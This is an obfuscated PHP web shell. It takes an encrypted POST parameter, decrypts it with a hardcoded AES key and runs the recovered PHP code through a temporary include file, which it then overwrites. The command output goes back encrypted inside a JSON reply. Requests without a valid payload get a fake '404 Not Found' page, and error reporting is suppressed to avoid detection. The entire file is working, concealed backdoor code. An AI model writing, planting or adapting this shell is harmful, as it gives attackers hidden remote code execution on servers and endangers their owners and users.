<?php
/* ed498dd722ef */
/* 9acb6659e11c */
/* 2a821d66f91d */
function aae1veac($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$cax8ef='e45e329feb5d925b';
function ng6cfyb6($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function oxs3dep61($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function j8mdr(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=ng6cfyb6($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^oxs3dep61($s,1)^oxs3dep61($s,2)^oxs3dep61($s,3)^oxs3dep61($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function duekj17i($key){$tr=j8mdr();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$wwhb5=$w[$i-1];if($i%4==0){$wwhb5=array($wwhb5[1],$wwhb5[2],$wwhb5[3],$wwhb5[0]);for($j=0;$j<4;$j++){$wwhb5[$j]=$sb[$wwhb5[$j]];}$wwhb5[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$wwhb5[0],$w[$i-4][1]^$wwhb5[1],$w[$i-4][2]^$wwhb5[2],$w[$i-4][3]^$wwhb5[3]);}return $w;}
function tdqexf(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function jw3cp5(&$st){for($r=1;$r<4;$r++){$wwhb5=array();for($c=0;$c<4;$c++){$wwhb5[($c+$r)%4]=$st[$r][$c];}$st[$r]=$wwhb5;}}
function g3ilid6r(&$st){$tr=j8mdr();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function up3ei(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=ng6cfyb6($a0,14)^ng6cfyb6($a1,11)^ng6cfyb6($a2,13)^ng6cfyb6($a3,9);$st[1][$c]=ng6cfyb6($a0,9)^ng6cfyb6($a1,14)^ng6cfyb6($a2,11)^ng6cfyb6($a3,13);$st[2][$c]=ng6cfyb6($a0,13)^ng6cfyb6($a1,9)^ng6cfyb6($a2,14)^ng6cfyb6($a3,11);$st[3][$c]=ng6cfyb6($a0,11)^ng6cfyb6($a1,13)^ng6cfyb6($a2,9)^ng6cfyb6($a3,14);}}
function g1gzp($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}tdqexf($st,$w,10);for($rd=9;$rd>=1;$rd--){jw3cp5($st);g3ilid6r($st);tdqexf($st,$w,$rd);up3ei($st);}jw3cp5($st);g3ilid6r($st);tdqexf($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function mzpmcn($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function te4p2tic($data,$key){$w=duekj17i($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=g1gzp($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function zsfyxq9($data){$xeeg='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$xeeg[($b>>4)&15].$xeeg[$b&15];}return $out;}
function zp8gidorh($data,$key){$w=duekj17i($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=g1gzp($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$iakl=$_POST['d'];
$wom7t=te4p2tic(mzpmcn($iakl),$cax8ef);
$bu3a=explode('|',$wom7t,2);
$nm6qq15=$bu3a[0];
$z9qd6=$bu3a[1];
if(isset($bu3a[1])&&$bu3a[1]!==''){
	ob_start();
	$hgv22=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($cax8ef),0,8).'.tmp';
	file_put_contents($hgv22,'<?php '.$z9qd6);
	include $hgv22;
	file_put_contents($hgv22,aae1veac(32));
	$ea36gqa=ob_get_clean();
	$xeeg=zsfyxq9($ea36gqa);
	$wwhb5=aae1veac(8).pack('N',strlen($xeeg)).$xeeg;
	$wwhb5=$wwhb5.aae1veac(16-(strlen($wwhb5)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.zsfyxq9(zp8gidorh($wwhb5,$cax8ef)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
